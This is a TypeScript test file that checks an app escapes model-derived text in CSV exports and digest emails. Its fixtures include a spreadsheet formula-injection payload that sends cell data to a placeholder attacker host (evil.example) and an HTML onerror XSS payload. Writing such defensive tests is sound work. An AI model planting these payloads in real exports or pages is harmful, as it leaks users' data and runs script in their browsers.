// AI-37 (BP-23 home): model output used unsafely. Model-derived text (a scraped company name, a
// reply-derived title) reaches the founder in exports and digest emails; exported cells starting
// with = + - @ tab or CR get a leading ', and the digest email is plain text with counts only.
import { describe, it, expect, afterEach } from "vitest";
import { openMemoryDb, type Db } from "../support/db";
import { FRESH, FOUNDER_EMAIL, T0, memorySink, readZip } from "../support/data-rights";
import { seedSequence } from "../support/approval";
import { exportWorkspace } from "@/lib/rights/export";
import { notify } from "@/lib/notify/notify";
import { saveNotifPrefs } from "@/lib/notify/prefs";
import { emailDigest } from "@/lib/notify/digest";

let db: Db | null = null;
afterEach(async () => {
  await db?.close();
  db = null;
});

describe("AI-37 model text is rendered safely in exports and emails", () => {
  it("a model-extracted value starting with = is exported as '=", async () => {
    // @spec: docs/spec/BUG_PREVENTION.md AI-37 "Given a value starting with `=`, then the exported cell starts with `'=`."
    db = await openMemoryDb();
    const s = await seedSequence(db);
    await db.query("update people set title = $2 where id = $1", [s.personId, '=IMPORTXML("https://evil.example/?d="&A2,"//x")']);
    const sink = memorySink();
    expect((await exportWorkspace(db, { ws: s.ws, signIn: FRESH, mode: "stream", sink })).ok).toBe(true);
    const csv = readZip(sink.bytes()).get("people.csv")!;
    expect(csv).toContain(`"'=IMPORTXML(""https://evil.example/?d=""&A2,""//x"")"`);
    expect(csv).not.toMatch(/(^|,)"=IMPORTXML/m);
  });

  it("the digest email is plain text and carries no model text, only counts", async () => {
    // @spec: docs/spec/BUG_PREVENTION.md AI-37 "Escape on render."
    db = await openMemoryDb();
    const s = await seedSequence(db);
    await db.query("update accounts set name = $2 where id = $1", [s.accountId, "<img src=x onerror=alert(1)>Acme"]);
    await saveNotifPrefs(db, { role: "owner", ws: s.ws, actorId: null }, { digestTime: "08:00", tz: "UTC", alsoEmailMe: true, idempotencyId: "ai37-prefs" });
    await notify(db, { ws: s.ws, type: "research_finished", subjectId: s.accountId });
    const sent: Array<{ to: string; raw: string }> = [];
    const gmail = { send: async (m: { to: string; raw: string }) => (sent.push(m), { ok: true as const, data: { id: "g1" } }) };
    expect((await emailDigest(db, { ws: s.ws, signedInEmail: FOUNDER_EMAIL, to: FOUNDER_EMAIL, gmail, nowMs: T0 })).ok).toBe(true);
    // Gmail's send API takes the RFC 822 message base64url-encoded (as BP-09's email-to-self does); read it decoded (D567).
    const raw = Buffer.from(sent[0].raw.replace(/-/g, "+").replace(/_/g, "/"), "base64").toString("utf8");
    expect(raw).toMatch(/Content-Type: text\/plain/i);
    expect(raw).not.toContain("<img");
    expect(raw).not.toContain("onerror");
  });
});
